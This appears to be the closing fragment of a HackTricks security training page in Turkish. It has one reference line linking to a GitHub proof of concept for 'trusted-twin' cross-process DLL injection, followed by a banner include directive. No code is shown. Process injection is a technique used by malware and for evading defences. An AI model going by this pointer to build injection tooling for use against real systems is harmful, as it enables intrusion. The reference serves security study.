- [57] [Trusted-twin süreçler arası enjeksiyon PoC'si](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)

{{#include ../banners/hacktricks-training.md}}
